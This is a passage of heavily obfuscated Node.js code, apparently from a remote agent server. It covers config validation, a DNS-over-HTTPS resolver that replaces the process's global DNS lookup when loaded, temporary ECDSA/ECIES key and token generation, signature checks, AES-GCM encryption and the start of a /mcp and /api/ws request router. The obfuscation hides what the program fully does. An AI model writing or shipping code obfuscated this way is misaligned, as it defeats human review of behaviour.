        if (a0l['existsSync'](f))
            try {
                return a0l['readFileSync'](f, c[eU(0x5c2)])['trim']();
            } catch (g) {
            }
        return '';
    }
    static ['validate']() {
        const eV = a0dc, a = {
                'WIZzf': eV(0x622),
                'JsOeY': function (b, c) {
                    return b > c;
                },
                'bwzXX': eV(0xe97),
                'MxfAx': eV(0xc7b),
                'gTZzL': eV(0x91),
                'IoTVL': '\x0a💡\x20解决方法:'
            };
        if (!this[eV(0xe12)]) {
            const b = [];
            !this[eV(0x817)] && b['push'](a[eV(0xd87)]);
            !this['ECIES_PUBLIC_KEY_PEM'] && b['push']('ECIES_PUBKEY:\x20未设置环境变量且文件\x20keys/agent_ecies_pub.b64\x20不存在');
            if (a[eV(0x10a6)](b[eV(0x77b)], 0x0)) {
                const c = eV(0x119c)[eV(0x136)]('|');
                let d = 0x0;
                while (!![]) {
                    switch (c[d++]) {
                    case '0':
                        a0S[eV(0x384)](a[eV(0x22f)]);
                        continue;
                    case '1':
                        b['forEach'](f => a0S[eV(0x384)]('\x20\x20\x20•\x20'[eV(0x10da)](f)));
                        continue;
                    case '2':
                        a0S['debug'](a['MxfAx']);
                        continue;
                    case '3':
                        a0S['debug'](a[eV(0xdc9)]);
                        continue;
                    case '4':
                        process[eV(0x34f)](0x1);
                        continue;
                    case '5':
                        a0S[eV(0x16d)](a[eV(0xd25)]);
                        continue;
                    }
                    break;
                }
            }
        }
    }
    static [a0dc(0xc70)](a = {}) {
        const eW = a0dc, b = {
                'HOWsM': function (c, d) {
                    return c !== d;
                },
                'gqrzh': function (c, d) {
                    return c(d);
                },
                'xdTJj': function (c, d) {
                    return c !== d;
                },
                'iBpfq': function (c, d) {
                    return c(d);
                },
                'kDcXG': function (c, d) {
                    return c(d);
                },
                'wiXms': function (c, d) {
                    return c(d);
                },
                'NLXKf': function (c, d) {
                    return c(d);
                },
                'oSkSP': function (c, d) {
                    return c !== d;
                },
                'hcSCv': function (c, d) {
                    return c !== d;
                },
                'AFjNl': function (c, d) {
                    return c !== d;
                },
                'DGFQX': function (c, d) {
                    return c !== d;
                },
                'LwAlg': function (c, d) {
                    return c(d);
                },
                'nfuTS': function (c, d) {
                    return c(d);
                }
            };
        if (!a)
            return;
        b[eW(0xa8b)](a[eW(0x1163)], undefined) && b[eW(0xa8b)](a[eW(0x1163)], null) && (this[eW(0x1163)] = parseInt(b[eW(0x1037)](String, a[eW(0x1163)]), 0xa));
        a[eW(0x817)] && (this[eW(0x817)] = a[eW(0x817)][eW(0xa4d)]());
        a[eW(0x1af)] && (this['ECIES_PUBLIC_KEY_PEM'] = a['ECIES_PUBLIC_KEY_PEM'][eW(0xa4d)]());
        if (b[eW(0xf51)](a['KMODE'], undefined) && b[eW(0xf51)](a['KMODE'], null)) {
            const c = b['gqrzh'](String, a['KMODE'])[eW(0xa4d)]();
            if (/^(?:0|1|2|3|[12]q(?:uic)?)$/i['test'](c)) {
                const d = c[eW(0x9f4)](), f = /^[12]q/['test'](d);
                this[eW(0x4d9)] = f ? d[0x0] : d, this[eW(0xdc7)] = f;
            } else
                this['KMODE'] = '0', this['KMODE_QUIC'] = ![], a0S[eW(0xd20)](eW(0x8e5)[eW(0x10da)](b[eW(0xd78)](String, a[eW(0x4d9)]), '),\x20已回退\x200\x20(普通启动);\x20合法取值:\x200/1/2/3\x20及\x201q/2q\x20(quic\x20长形等价)'));
        }
        a['KNAME'] && b[eW(0xd78)](String, a[eW(0xfd5)])[eW(0xa4d)]() && (this['KNAME'] = b[eW(0x24d)](String, a[eW(0xfd5)])['trim']()), a[eW(0xbd4)] && String(a[eW(0xbd4)])[eW(0xa4d)]() && (this[eW(0xbd4)] = b['wiXms'](String, a[eW(0xbd4)])['trim']()), a[eW(0xd57)] && b[eW(0x8e3)](String, a[eW(0xd57)])[eW(0xa4d)]() && (this[eW(0xd57)] = String(a[eW(0xd57)])[eW(0xa4d)]()), b[eW(0xf51)](a['KHUB'], undefined) && b[eW(0x119d)](a[eW(0x205)], null) && (this[eW(0x205)] = a0az(b[eW(0xd78)](String, a[eW(0x205)]))), a[eW(0x920)] !== undefined && b[eW(0xcd0)](a[eW(0x920)], null) && (this['KHUB_PUBLIC_URL'] = String(a[eW(0x920)])[eW(0xa4d)]()[eW(0xe3b)](/\/+$/, '')), b[eW(0x114b)](a[eW(0x815)], undefined) && b[eW(0x410)](a[eW(0x815)], null) && (this['KHUB_PORTS'] = b[eW(0x59e)](a0a7, String(a['KHUB_PORTS']))), b[eW(0x114b)](a[eW(0xc37)], undefined) && b[eW(0xcd0)](a[eW(0xc37)], null) && (this[eW(0xc37)] = a0a7(b[eW(0x1015)](String, a[eW(0xc37)])));
    }
}
const a0aI = require(a0dc(0x3a3)), a0aJ = require(a0dc(0x30b));
class a0aK {
    static [a0dc(0xdc2)] = 0x1e;
    static [a0dc(0x393)] = 0x258;
    static [a0dc(0x5ce)] = 0x3c;
    static [a0dc(0xf5c)] = 0x3c;
    static [a0dc(0xbf6)] = 0x12c;
    static [a0dc(0xc9a)];
    static [a0dc(0xd47)] = null;
    constructor(a = {}) {
        const eX = a0dc, b = (a[eX(0x734)] && a[eX(0x734)]['length'] ? a['servers'] : a0aH[eX(0xcc9)])[eX(0xd29)](c => String(c)['trim']()[eX(0xe3b)](/\/+$/, ''))[eX(0x111e)](Boolean);
        this[eX(0x734)] = b[eX(0x77b)] ? b : [...a0aH[eX(0xcc9)]], this[eX(0xe6f)] = a[eX(0xe6f)] || 0xbb8, this[eX(0xb48)] = a[eX(0xb48)] || ((c, d, f) => this[eX(0x52f)](c, d, f)), this[eX(0x8f1)] = new Map(), this[eX(0x229)] = new Map(), this[eX(0x73e)] = this[eX(0x734)][eX(0xd29)](() => 0x0), this[eX(0x250)] = 0x0;
    }
    async [a0dc(0x7b6)](a, b) {
        const eY = a0dc, c = {
                'xyjpp': function (j, k) {
                    return j === k;
                },
                'XDimr': function (j, k) {
                    return j * k;
                },
                'wSAqT': function (j, k) {
                    return j + k;
                },
                'FxRjx': eY(0xdc),
                'tVenB': function (j, k) {
                    return j || k;
                },
                'qZEZZ': function (j, k) {
                    return j > k;
                }
            };
        b = c[eY(0x1122)](b, 0x0);
        const d = ''[eY(0x10da)](a, '|')[eY(0x10da)](b), f = Date[eY(0x50d)](), g = this[eY(0x8f1)][eY(0x951)](d);
        if (g && c[eY(0x277)](g[eY(0x14c)], f))
            return g[eY(0x51d)]['slice']();
        const h = this['inflight'][eY(0x951)](d);
        if (h)
            return h;
        const i = ((async () => {
            const eZ = eY, j = await this['queryAll'](a, b);
            if (c[eZ(0xc45)](j[eZ(0xe84)], 'ok') && j[eZ(0x51d)]['length']) {
                const k = c[eZ(0x24a)](Math[eZ(0x640)](Math['max'](j['ttl'], a0aK[eZ(0xdc2)]), a0aK[eZ(0x393)]), 0x3e8);
                return this[eZ(0x8f1)][eZ(0xaca)](d, {
                    'ips': j[eZ(0x51d)][eZ(0xb3a)](),
                    'expire': c['wSAqT'](Date['now'](), k)
                }), j[eZ(0x51d)][eZ(0xb3a)]();
            }
            if (c['xyjpp'](j['status'], c[eZ(0x12a)]))
                return this[eZ(0x8f1)]['set'](d, {
                    'ips': [],
                    'expire': c[eZ(0x10b2)](Date['now'](), a0aK[eZ(0x5ce)] * 0x3e8)
                }), [];
            return null;
        })());
        this[eY(0x229)]['set'](d, i);
        try {
            return await i;
        } finally {
            this[eY(0x229)][eY(0x7b1)](d);
        }
    }
    async ['queryAll'](a, b) {
        const f0 = a0dc, c = {
                'vuYyl': function (k, l) {
                    return k !== l;
                },
                'ukNIO': function (k, l) {
                    return k === l;
                },
                'IpWVy': f0(0xdc),
                'DWuyw': f0(0x384)
            }, d = [];
        if (b !== 0x6)
            d[f0(0x685)]([
                0x1,
                0x4
            ]);
        if (c[f0(0x7d4)](b, 0x4))
            d[f0(0x685)]([
                0x1c,
                0x6
            ]);
        const f = {
            0x4: [],
            0x6: []
        };
        let g = ![], h = ![], i = ![], j = a0aK['TTL_MAX'];
        for (const [k, l] of d) {
            try {
                const m = await this['queryOne'](a, k);
                c[f0(0x8d6)](m[f0(0xe84)], 'ok') && m[f0(0x51d)][f0(0x77b)] ? (g = !![], f[l] = m[f0(0x51d)], j = Math[f0(0x640)](j, m[f0(0x5e3)])) : h = !![];
            } catch (n) {
                i = !![];
            }
        }
        if (g)
            return {
                'status': 'ok',
                'ips': this[f0(0xaa8)](f[0x6], f[0x4]),
                'ttl': j
            };
        if (h && !i)
            return {
                'status': c['IpWVy'],
                'ips': [],
                'ttl': 0x0
            };
        return {
            'status': c[f0(0xad0)],
            'ips': [],
            'ttl': 0x0
        };
    }
    async ['queryOne'](a, b) {
        const f1 = a0dc, c = {
                'ZAGqC': function (f, g) {
                    return f < g;
                },
                'XuhgP': function (f, g) {
                    return f * g;
                },
                'WSIBK': function (f, g) {
                    return f === g;
                },
                'vMjzf': 'object',
                'DNHNw': function (f, g) {
                    return f === g;
                },
                'tkLBf': function (f, g) {
                    return f !== g;
                },
                'nEDOD': f1(0x810),
                'gweCX': function (f, g, h) {
                    return f(g, h);
                },
                'cgaud': 'all\x20doh\x20servers\x20failed'
            }, d = a0aK[f1(0x1180)](a);
        for (let f = 0x0; c[f1(0x89e)](f, this[f1(0x734)]['length']); f++) {
            if (c[f1(0x89e)](Date[f1(0x50d)](), this[f1(0x73e)][f]))
                continue;
            let g;
            try {
                g = await this[f1(0xb48)](this[f1(0x734)][f], d, b);
            } catch (l) {
                this[f1(0x73e)][f] = Date[f1(0x50d)]() + c[f1(0xab3)](a0aK[f1(0xf5c)], 0x3e8);
                continue;
            }
            const h = g && c[f1(0xbfe)](typeof g, c[f1(0xd88)]) ? g['Status'] || 0x0 : 0x1;
            if (c[f1(0x70b)](h, 0x3))
                return {
                    'status': f1(0xdc),
                    'ips': [],
                    'ttl': 0x0
                };
            if (c[f1(0x8e0)](h, 0x0))
                continue;
            const j = [];
            let k = a0aK[f1(0x393)];
            for (const m of g['Answer'] || []) {
                if (!m || c[f1(0x8e0)](m[f1(0x143)], b))
                    continue;
                if (c['tkLBf'](typeof m[f1(0xb72)], c[f1(0x185)]) || !a0aK[f1(0xe63)](m[f1(0xb72)], b))
                    continue;
                j['push'](m[f1(0xb72)]);
                const n = c[f1(0x35e)](parseInt, m[f1(0x90)], 0xa);
                if (Number['isFinite'](n))
                    k = Math['min'](k, n);
            }
            if (j[f1(0x77b)])
                return {
                    'status': 'ok',
                    'ips': [...new Set(j)],
                    'ttl': k
                };
            return {
                'status': f1(0xdc),
                'ips': [],
                'ttl': 0x0
            };
        }
        throw new Error(c[f1(0x429)]);
    }
    [a0dc(0x52f)](a, b, c) {
        const f2 = a0dc, d = {
                'EuVek': function (f, g) {
                    return f !== g;
                },
                'ZuNMT': function (f, g) {
                    return f(g);
                },
                'IUgBu': f2(0xb72),
                'JPBZo': 'end',
                'cPSbo': f2(0xe27),
                'qeJTo': 'GET',
                'PWHks': f2(0x580),
                'zLoPM': f2(0x384)
            };
        return new Promise((f, g) => {
            const f3 = f2, h = {
                    'PJOZg': function (j, k) {
                        return j(k);
                    },
                    'TMQDz': d[f3(0x293)]
                }, i = a0h[f3(0x5c7)](''[f3(0x10da)](a, f3(0x526))[f3(0x10da)](d[f3(0xc0c)](encodeURIComponent, b), f3(0x356))[f3(0x10da)](c), {
                    'method': d[f3(0x98c)],
                    'timeout': this[f3(0xe6f)],
                    'headers': {
                        'accept': f3(0x45c),
                        'user-agent': f3(0x110c)[f3(0x10da)](a0aH[f3(0x78a)])
                    }
                }, j => {
                    const f4 = f3;
                    if (d[f4(0xad5)](j[f4(0x52a)], 0xc8)) {
                        j[f4(0xcc1)](), d[f4(0xc0c)](g, new Error(f4(0x3a4)[f4(0x10da)](j[f4(0x52a)])));
                        return;
                    }
                    const k = [];
                    j['on'](d[f4(0xcf7)], l => k[f4(0x685)](l)), j['on'](d[f4(0x1198)], () => {
                        const f5 = f4;
                        try {
                            h['PJOZg'](f, JSON['parse'](Buffer['concat'](k)[f5(0x1165)](h[f5(0xe16)])));
                        } catch (l) {
                            h['PJOZg'](g, l);
                        }
                    });
                });
            i['on'](d[f3(0x346)], () => i['destroy'](new Error('doh\x20timeout'))), i['on'](d[f3(0x464)], g), i[f3(0x199)]();
        });
    }
    [a0dc(0x35a)](a) {
        const f6 = a0dc, b = {
                'ZGDzu': function (d, f) {
                    return d >= f;
                },
                'taHKm': function (d, f) {
                    return d * f;
                }
            }, c = Date[f6(0x50d)]();
        b[f6(0xfb1)](c - this[f6(0x250)], b[f6(0xb7e)](a0aK[f6(0xbf6)], 0x3e8)) && (this[f6(0x250)] = c, a0S[f6(0xd20)](f6(0xa80)[f6(0x10da)](a, f6(0xb31))));
    }
    [a0dc(0xaa8)](a, b) {
        const f7 = a0dc, c = [...new Set(a)], d = [...new Set(b)];
        if (!c[f7(0x77b)])
            return d;
        if (!d['length'])
            return c;
        return this['ipv6Usable']() ? c[f7(0x10da)](d) : d['concat'](c);
    }
    [a0dc(0x2ba)]() {
        const f8 = a0dc;
        if (a0aK['_ipv6Usable'] === undefined)
            try {
                const a = a0aJ[f8(0xf1d)](f8(0x3e9));
                a[f8(0x23b)](), a0aK[f8(0xc9a)] = !![];
            } catch (b) {
                a0aK['_ipv6Usable'] = ![];
            }
        return a0aK[f8(0xc9a)];
    }
    static [a0dc(0xe63)](a, b) {
        const f9 = a0dc;
        return a0i[f9(0xe8b)](a) === (b === 0x1 ? 0x4 : 0x6);
    }
    static [a0dc(0x1180)](a) {
        const fa = a0dc;
        if (/^[\x00-\x7F]*$/['test'](a))
            return a;
        try {
            return new URL('http://'['concat'](a))[fa(0xe37)];
        } catch (b) {
            return a;
        }
    }
}
const a0aL = a0aI['lookup'];
function a0aM(a, b) {
    const fb = a0dc, c = {
            'UAQQq': function (f, g) {
                return f === g;
            },
            'RISxP': 'ENOTFOUND',
            'cIIbe': fb(0x7a3),
            'pHYHW': function (f, g) {
                return f(g);
            },
            'RpieF': function (f, g, h) {
                return f(g, h);
            },
            'uhJUf': function (f, g) {
                return f !== g;
            },
            'qlFLO': 'string',
            'zUwBg': fb(0x443),
            'zlpzz': function (f, g) {
                return f || g;
            },
            'eOgXG': fb(0x1130),
            'LJqWG': fb(0x272),
            'qVGZU': function (f, g) {
                return f === g;
            },
            'KjWJe': 'IPv6',
            'XfEnm': fb(0xf39),
            'VAJoW': function (f, g) {
                return f !== g;
            },
            'YfmQW': fb(0xf58),
            'Qavuj': function (f, g) {
                return f === g;
            }
        }, d = b || a0aL;
    return function f(g, h, i) {
        const fc = fb;
        c[fc(0x37f)](typeof h, fc(0x9a1)) && (i = h, h = {});
        if (c[fc(0x42a)](typeof g, c['qlFLO']) || !g || a0i[fc(0xe8b)](g))
            return d[fc(0x392)](a0aI, g, h, i);
        const j = h || {};
        let k = c[fc(0x37f)](typeof j, c[fc(0x7e6)]) ? j[fc(0xb1f)] || 0x0 : c[fc(0xa76)](j, 0x0);
        if (k === c[fc(0xa41)] || k === c[fc(0x9f0)])
            k = 0x4;
        else {
            if (c[fc(0x897)](k, c[fc(0x104e)]) || k === c[fc(0x600)])
                k = 0x6;
            else {
                if (c[fc(0x6e9)](typeof k, c[fc(0xd32)]))
                    k = 0x0;
            }
        }
        const l = c[fc(0xf57)](typeof j, 'object') && !!j[fc(0x2d6)];
        a[fc(0x7b6)](g, k)['then'](m => {
            const fd = fc;
            if (c[fd(0x37f)](m, null))
                return a[fd(0x35a)](g), d['call'](a0aI, g, h, i);
            if (!m[fd(0x77b)]) {
                const n = new Error(fd(0x712)[fd(0x10da)](g, fd(0xfe9)));
                return n[fd(0x975)] = c[fd(0x304)], n[fd(0x158)] = c[fd(0x8fc)], n[fd(0xe37)] = g, c[fd(0x476)](i, n);
            }
            l ? c[fd(0xe6b)](i, null, m[fd(0xd29)](o => ({
                'address': o,
                'family': a0i[fd(0xe8b)](o)
            }))) : i(null, m[0x0], a0i['isIP'](m[0x0]));
        })[fc(0x3e6)](m => i(m || new Error('secure\x20dns\x20internal\x20error')));
    };
}
function a0aN(a = null) {
    const fe = a0dc, b = {
            'bzCVo': function (f, g) {
                return f === g;
            },
            'OMXPL': function (f, g) {
                return f !== g;
            },
            'YWvyX': function (f, g, h) {
                return f(g, h);
            }
        };
    if (a0aK[fe(0xd47)])
        return a0aK[fe(0xd47)];
    const c = String(b['bzCVo'](a, null) ? a0aH['DNS_MODE'] : a)[fe(0xa4d)]()[fe(0x9f4)]();
    if (b['OMXPL'](c, 'on'))
        return null;
    let d = null;
    return a0aH[fe(0x92e)] && (d = a0aH['DOH_SERVERS']['split'](/[,\s]+/)[fe(0xd29)](f => f['trim']())[fe(0x111e)](Boolean)), a0aK[fe(0xd47)] = new a0aK({ 'servers': d }), a0aI[fe(0xe66)] = b[fe(0x10be)](a0aM, a0aK[fe(0xd47)], a0aL), a0S[fe(0xc59)](fe(0xb9f)[fe(0x10da)](a0aK['_globalHook'][fe(0x734)][fe(0x801)](',\x20'))), a0aK['_globalHook'];
}
a0aN();
class a0aO {
    constructor() {
        const ff = a0dc;
        this[ff(0xaa7)] = null, this[ff(0xd2a)] = null;
    }
    ['getOrCreate'](a) {
        const fg = a0dc, b = { 'NCGxK': fg(0x9a1) };
        this[fg(0x1059)]();
        if (this['_key']) {
            if (this[fg(0xaa7)][fg(0x902)] === a * 0xe10)
                return this[fg(0xaa7)];
            const c = this[fg(0xaa7)]['key_id'];
            this[fg(0xaa7)] = null, a0S[fg(0xd20)](fg(0x10cc)[fg(0x10da)](c));
            if (typeof this[fg(0xd2a)] === b[fg(0xcc)])
                try {
                    this[fg(0xd2a)]();
                } catch (d) {
                    a0S[fg(0x384)](fg(0x96)[fg(0x10da)](d[fg(0x163)]));
                }
        }
        return this['_key'] = this[fg(0x4ef)](a), a0S[fg(0xc59)](fg(0x1b7)[fg(0x10da)](this[fg(0xaa7)][fg(0xf1e)], fg(0x95b))[fg(0x10da)](a, fg(0xbf8))), this['_key'];
    }
    [a0dc(0xb8b)]() {
        const fh = a0dc;
        this['_expireCurrent']();
        if (this[fh(0xaa7)])
            return this[fh(0xaa7)][fh(0x140)];
        return null;
    }
    ['getActiveEciesPub']() {
        const fi = a0dc;
        this[fi(0x1059)]();
        if (this[fi(0xaa7)])
            return this['_key'][fi(0x89c)];
        return null;
    }
    [a0dc(0xff6)](c) {
        const fj = a0dc, d = {
                'CZncT': function (h, i) {
                    return h !== i;
                },
                'mhxhY': fj(0xe27),
                'oYqAJ': function (h, i) {
                    return h === i;
                }
            };
        this[fj(0x1059)]();
        if (!this['_key'] || !this[fj(0xaa7)][fj(0x107c)] || d['CZncT'](typeof c, fj(0x810)) || !c)
            return ![];
        const f = Buffer[fj(0x877)](c, d[fj(0x159)]), g = Buffer['from'](this[fj(0xaa7)][fj(0x107c)], d[fj(0x159)]);
        return d[fj(0x1c8)](f[fj(0x77b)], g[fj(0x77b)]) && a0k['timingSafeEqual'](f, g);
    }
    [a0dc(0x109c)]() {
        const fk = a0dc;
        return this[fk(0x1059)](), this[fk(0xaa7)];
    }
    [a0dc(0x1059)]() {
        const fl = a0dc;
        if (this[fl(0xaa7)] && this[fl(0x10b9)](this[fl(0xaa7)])) {
            const a = this[fl(0xaa7)][fl(0xf1e)];
            this[fl(0xaa7)] = null, a0S['warn']('🔄\x20[TempKey]\x20临时密钥已过期:\x20key_id='[fl(0x10da)](a));
            if (typeof this[fl(0xd2a)] === fl(0x9a1))
                try {
                    this[fl(0xd2a)]();
                } catch (b) {
                    a0S[fl(0x384)](fl(0x1168)[fl(0x10da)](b['message']));
                }
        }
    }
    [a0dc(0x10b9)](a) {
        const fm = a0dc, b = {
                'gOauK': function (c, d) {
                    return c >= d;
                },
                'UpukV': function (c, d) {
                    return c / d;
                }
            };
        return b[fm(0xa6f)](Math[fm(0xf06)](b[fm(0xf77)](Date[fm(0x50d)](), 0x3e8)), a['expires_at']);
    }
    [a0dc(0x4ef)](a) {
        const fn = a0dc, b = {
                'dPPlQ': fn(0xc64),
                'lpBai': fn(0x2d8),
                'WOxRy': 'jwk',
                'qtIoT': fn(0xa5e),
                'OKmoV': 'der',
                'txTvS': function (o, p) {
                    return o - p;
                },
                'BjkEN': function (o, p) {
                    return o / p;
                },
                'ddYLP': function (o, p) {
                    return o * p;
                },
                'abcsa': 'hex',
                'WxsnZ': function (o, p) {
                    return o + p;
                },
                'ctNXW': fn(0xd8d),
                'jWvYl': fn(0xc23)
            }, {
                privateKey: c,
                publicKey: d
            } = a0k[fn(0xd4e)]('ec', { 'namedCurve': 'prime256v1' }), f = c[fn(0x695)]({
                'type': b[fn(0x36b)],
                'format': b[fn(0x2ea)]
            }), g = d[fn(0x695)]({
                'type': fn(0xa5e),
                'format': b[fn(0x2ea)]
            }), h = a0k[fn(0x28f)](0x20), i = Buffer[fn(0x877)](a0C['getPublicKey'](h, ![])), j = c['export']({ 'format': b[fn(0x9a6)] }), k = d[fn(0x695)]({
                'type': b[fn(0x43c)],
                'format': b[fn(0x106)]
            }), l = k['subarray'](b[fn(0x4ff)](k[fn(0x77b)], 0x41)), m = Math[fn(0xf06)](b[fn(0x118b)](Date['now'](), 0x3e8)), n = b[fn(0xc0a)](a, 0xe10);
        return {
            'key_id': a0k['randomBytes'](0x8)['toString'](b['abcsa']),
            'created_at': m,
            'expires_at': b[fn(0x603)](m, n),
            'ttl_seconds': n,
            'ecdsa_private_key': f,
            'ecdsa_public_key': g,
            'ecies_private_key': h[fn(0x1165)](b[fn(0xb78)]),
            'ecies_public_key': i['toString'](b['abcsa']),
            'ecdsa_private_hex': Buffer[fn(0x877)](j['d'], b[fn(0xdf6)])[fn(0x1165)](fn(0xc41)),
            'ecdsa_public_b64': Buffer['from'](a0B[fn(0x521)][fn(0x9d4)](l)['toBytes'](!![]))[fn(0x1165)](b['jWvYl']),
            'ecies_public_b64': Buffer[fn(0x877)](a0C['getPublicKey'](h, !![]))[fn(0x1165)](b[fn(0x1082)]),
            'mcp_token': a0k[fn(0x28f)](0x20)[fn(0x1165)](b['jWvYl'])[fn(0xe3b)](/\+/g, '-')[fn(0xe3b)](/\//g, '_')['replace'](/=+$/g, ''),
            'ecdsa_vk': d,
            'ecies_pub': i
        };
    }
}
class a0aP {
    constructor(a, b) {
        const fo = a0dc, c = {
                'XZfAo': function (d, f) {
                    return d(f);
                },
                'KUzfx': 'P-256',
                'sQSzr': fo(0x4eb)
            };
        this[fo(0xfd2)] = null, this[fo(0x329)] = null;
        if (a)
            try {
                const d = a[fo(0xa4d)]();
                if (d['startsWith'](fo(0x120)))
                    this[fo(0xfd2)] = a0k[fo(0xb5e)](d);
                else {
                    const f = Buffer[fo(0x877)](d, fo(0xc23)), g = a0B['Point']['fromBytes'](f), h = g[fo(0x4fb)](![]), i = m => m[fo(0x1165)](fo(0xc23))[fo(0xe3b)](/\+/g, '-')[fo(0xe3b)](/\//g, '_')[fo(0xe3b)](/=/g, ''), j = i(Buffer[fo(0x877)](h[fo(0xb3a)](0x1, 0x21))), k = c['XZfAo'](i, Buffer[fo(0x877)](h[fo(0xb3a)](0x21, 0x41))), l = {
                            'kty': 'EC',
                            'crv': c[fo(0x714)],
                            'x': j,
                            'y': k
                        };
                    this['ecdsaPubkey'] = a0k[fo(0xb5e)]({
                        'key': l,
                        'format': c[fo(0xd5c)]
                    });
                }
            } catch (m) {
                a0S[fo(0x384)](fo(0xff7)[fo(0x10da)](m[fo(0x163)])), this['ecdsaPubkey'] = null;
            }
        if (b)
            try {
                this['eciesPubkey'] = a0w[fo(0x8bf)](b[fo(0xa4d)]());
            } catch (n) {
                a0S['warn'](fo(0x1101)[fo(0x10da)](n[fo(0x163)]));
            }
    }
    [a0dc(0x1117)](a, b, c, d, f, g, h = null) {
        const fp = a0dc, i = {
                'IaOOn': 'ECDSA\x20public\x20key\x20not\x20loaded',
                'tEyhv': function (j, k) {
                    return j(k);
                },
                'AmYeI': function (j, k) {
                    return j > k;
                },
                'HQtyr': function (j, k) {
                    return j - k;
                },
                'NUMlS': function (j, k) {
                    return j - k;
                },
                'daKzB': fp(0x68e),
                'xzRxB': 'temp',
                'JQWnB': fp(0xb64)
            };
        if (!this['ecdsaPubkey'])
            throw new Error(i[fp(0x7d2)]);
        try {
            const j = i[fp(0x818)](parseInt, f), k = Math[fp(0xf06)](Date['now']() / 0x3e8);
            if (i[fp(0x688)](Math[fp(0xf2b)](i['HQtyr'](k, j)), a0aH['TIMESTAMP_WINDOW']))
                throw new Error('Timestamp\x20expired:\x20diff='[fp(0x10da)](Math[fp(0xf2b)](i[fp(0x927)](k, j)), fp(0x6b2))[fp(0x10da)](a0aH[fp(0xaf8)], 's'));
            const l = a0aQ(a, b, c, d, f);
            if (this[fp(0xbd5)](this[fp(0xfd2)], l, g))
                return i[fp(0x9f1)];
            if (h && this[fp(0xbd5)](h, l, g))
                return i[fp(0x597)];
            throw new Error(i[fp(0x735)]);
        } catch (m) {
            throw new Error(fp(0x99a)[fp(0x10da)](m[fp(0x163)]));
        }
    }
    [a0dc(0xbd5)](a, b, c) {
        const fq = a0dc, d = { 'wjpEu': fq(0xba7) };
        if (!a)
            return ![];
        try {
            const f = a0w[fq(0x8bf)](c), g = a0k[fq(0x468)](d[fq(0x881)]);
            return g[fq(0xb10)](b), g['verify'](a, f);
        } catch (h) {
            return ![];
        }
    }
    ['encryptResponse'](a, b = null) {
        const fr = a0dc, c = {
                'RBIGV': fr(0x707),
                'oeLZp': fr(0x700),
                'UZvfG': function (d, f, g) {
                    return d(f, g);
                },
                'nnZEL': fr(0xc23)
            };
        if (a0aH[fr(0xe12)])
            return JSON[fr(0xe5f)](a);
        if (!this[fr(0x329)])
            throw new Error(c[fr(0x3e4)]);
        try {
            const d = JSON[fr(0xe5f)](a), f = Buffer[fr(0x877)](d, c[fr(0xda9)]), g = b || Buffer[fr(0x877)](this['eciesPubkey']), h = c[fr(0xeef)](a0v, g, f);
            return Buffer[fr(0x877)](h)['toString'](c[fr(0x114c)]);
        } catch (i) {
            throw new Error(fr(0x78b)[fr(0x10da)](i['message']));
        }
    }
    [a0dc(0xdc1)](a, b) {
        const ft = a0dc, c = {
                'QbiDn': ft(0xc23),
                'AIOzc': ft(0xe27),
                'frJZK': ft(0xed7)
            };
        if (!b || b[ft(0x77b)] !== 0x20)
            throw new Error(ft(0x10a2));
        try {
            const d = Buffer['from'](a, c[ft(0x46d)])[ft(0x1165)](c[ft(0x948)]), f = JSON[ft(0x29e)](d);
            if (!f[ft(0x8b2)] || !f[ft(0xc92)] || !f['ciphertext'])
                throw new Error(c[ft(0x5a0)]);
            const g = Buffer[ft(0x877)](f[ft(0x8b2)], c['QbiDn']), h = Buffer[ft(0x877)](f[ft(0xc92)], c[ft(0x46d)]), i = Buffer['from'](f[ft(0x18c)], c['QbiDn']), j = a0k[ft(0x987)]('aes-256-gcm', b, g);
            j[ft(0x1d3)](h);
            let k = j[ft(0xb10)](i, null, c[ft(0x948)]);
            return k += j[ft(0xc02)](c['AIOzc']), k;
        } catch (l) {
            throw new Error('AES\x20Decrypt\x20Error:\x20'[ft(0x10da)](l[ft(0x163)]));
        }
    }
    [a0dc(0xdb9)](a, b) {
        const fu = a0dc, c = {
                'mMcxi': function (d, f) {
                    return d !== f;
                },
                'UlXLw': 'aes-256-gcm',
                'WAXAt': fu(0xc23),
                'MhiOJ': 'utf8'
            };
        if (!b || c[fu(0x844)](b[fu(0x77b)], 0x20))
            throw new Error(fu(0x4b4));
        try {
            const d = a0k['randomBytes'](0xc), f = a0k['createCipheriv'](c[fu(0xadf)], b, d), g = Buffer[fu(0x10da)]([
                    f['update'](a),
                    f[fu(0xc02)]()
                ]), h = f['getAuthTag'](), i = {
                    'nonce': d[fu(0x1165)](c[fu(0x118a)]),
                    'tag': h['toString'](c[fu(0x118a)]),
                    'ciphertext': g[fu(0x1165)](fu(0xc23))
                };
            return Buffer[fu(0x877)](JSON['stringify'](i), c[fu(0x2a8)])[fu(0x1165)](c[fu(0x118a)]);
        } catch (j) {
            throw new Error(fu(0x42d)[fu(0x10da)](j['message']));
        }
    }
}
function a0aQ(a, b, c, d, f) {
    const fv = a0dc, g = {
            'ninTA': 'sha256',
            'lhHrU': fv(0xc41)
        };
    return !c && (c = a0k['createHash'](g[fv(0x857)])[fv(0xb10)](Buffer[fv(0xd72)](0x0))[fv(0xf11)](g[fv(0xb62)])), ''[fv(0x10da)](a, '\x0a')[fv(0x10da)](b, '\x0a')[fv(0x10da)](c, '\x0a')[fv(0x10da)](d, '\x0a')['concat'](f);
}
function a0aR(a, b = null) {
    const fw = a0dc, c = {
            'XJjdH': fw(0x4b5),
            'jhOSr': fw(0x1d6),
            'wCkTr': fw(0xdff),
            'XSvgY': function (d, f) {
                return d === f;
            },
            'XfgbC': fw(0x390),
            'bRzNh': fw(0x154),
            'zYCgT': '/api/baseinfo',
            'anItx': fw(0x810),
            'PdAwP': 'utf8',
            'JeSFF': fw(0xc23),
            'mXjKs': 'true',
            'NxBaL': fw(0x114a),
            'BnYSY': fw(0xdda),
            'QzhQs': '/api/ws/',
            'AdUoq': function (d) {
                return d();
            },
            'aMdtz': function (d, f) {
                return d === f;
            },
            'HYblt': '/mcp',
            'NBbWL': function (d, f) {
                return d === f;
            },
            'KgGaX': fw(0xda5),
            'WUmVa': function (d, f) {
                return d === f;
            },
            'vhcVJ': fw(0x8d2),
            'qKKjp': function (d) {
                return d();
            },
            'GFHnH': function (d, f) {
                return d !== f;
            },
            'UXHzI': fw(0x1f9),
            'ttuuX': fw(0x7ec),
            'FItAT': 'POST,\x20OPTIONS',
            'BlPID': 'Method\x20Not\x20Allowed',
            'eAaDi': fw(0x10ea),
            'yozVn': fw(0xcc6),
            'whOti': function (d, f) {
                return d(f);
            },
